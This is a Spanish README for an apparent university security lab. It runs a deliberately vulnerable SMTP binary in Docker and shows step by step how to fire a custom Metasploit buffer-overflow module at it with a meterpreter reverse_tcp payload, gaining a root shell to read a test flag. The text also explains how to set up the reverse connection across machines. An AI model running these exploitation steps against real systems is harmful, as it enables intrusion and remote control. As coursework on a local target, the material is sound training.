# Laboratorio SMTP vulnerable para la Parte 3 de SSI

Este paquete levanta el binario `smtp1.32.bin` en un contenedor Docker, con una
flag de prueba en `/flag/flag.txt`.

Contenido:

- `Dockerfile` — imagen con Debian + socat + el binario.
- `docker-compose.yml` — para levantarlo con un solo comando.
- `smtp-lab-image.tar.gz` — imagen ya construida, para cargarla sin internet.
- `smtp1.32.bin` — el binario del profesor.
- `smtp_bof_ssi09.rb` — el módulo de Metasploit de la Parte 3.
- `run_target.sh` — alternativa sin Docker, por si no puedes usar contenedores.

---

## 1. Descomprimir y entrar en la carpeta

```bash
unzip ssi-smtp-docker.zip
cd ssi-smtp-docker
```

## 2. Preparar la imagen

Puedes cargar la imagen ya construida, sin necesidad de internet:

```bash
docker load -i smtp-lab-image.tar.gz
```

O construirla tú a partir del `Dockerfile`:

```bash
docker build -t ssi/smtp-lab .
```

## 3. Arrancar el servicio

La opción recomendada, si `msfconsole` se ejecuta en la misma máquina, es usar
la red del host:

```bash
docker run -d --name smtp-lab --network host ssi/smtp-lab
```

También puedes usar Docker Compose:

```bash
docker compose up -d --build
```

Comprueba que está escuchando:

```bash
docker ps
nc -vz 127.0.0.1 4309
```

Debería responder algo como:

```text
250 sender <A> ok
250 sender <B> ok
354 go ahead
```

## 4. Copiar el módulo a Metasploit

```bash
mkdir -p ~/.msf4/modules/exploits/ssi
cp smtp_bof_ssi09.rb ~/.msf4/modules/exploits/ssi/
```

## 5. Lanzar Metasploit

```bash
msfconsole
```

Dentro de la consola:

```text
reload_all
use exploit/ssi/smtp_bof_ssi09
set RHOSTS 127.0.0.1
set RPORT 4309
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST 127.0.0.1
set LPORT 4444
exploit -j
```

Espera unos segundos y comprueba la sesión:

```text
sessions -l
sessions -i 1
```

Dentro de Meterpreter:

```text
sysinfo
getuid
cat /flag/flag.txt
```

La flag de prueba debe ser:

```text
FLAG{prueba_docker_ssi}
```

## 6. Parar el contenedor

```bash
docker rm -f smtp-lab
```

O, si usaste Compose:

```bash
docker compose down
```

---

## Si `msfconsole` no está en la misma máquina que Docker

Si Metasploit corre en otra máquina o en otro contenedor, `127.0.0.1` no vale.
En ese caso arranca el servicio publicando el puerto:

```bash
docker run -d --name smtp-lab -p 4309:4309 ssi/smtp-lab
```

Y en Metasploit:

```text
set RHOSTS <IP_de_la_maquina_donde_esta_Docker>
set RPORT 4309
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST <IP_de_la_maquina_donde_esta_msfconsole>
set LPORT 4444
exploit -j
```

La IP de `LHOST` tiene que ser alcanzable desde el contenedor. Si no vuelve la
conexión inversa, lo más fácil es ejecutar `msfconsole` en la misma máquina que
Docker y usar `--network host` como en el apartado 3.

## Si no puedes usar Docker

El paquete incluye `run_target.sh`. En la misma máquina donde ejecutes
`msfconsole`:

```bash
chmod +x run_target.sh
./run_target.sh 4309
```

Y luego usa `RHOSTS 127.0.0.1`, `RPORT 4309`, `LHOST 127.0.0.1` y
`LPORT 4444`.

## Nota

El servicio se queda escuchando hasta que pares el contenedor. El binario se
ejecuta como `root` dentro del contenedor, así que Meterpreter también correrá
como `root` y podrá leer `/flag/flag.txt`.
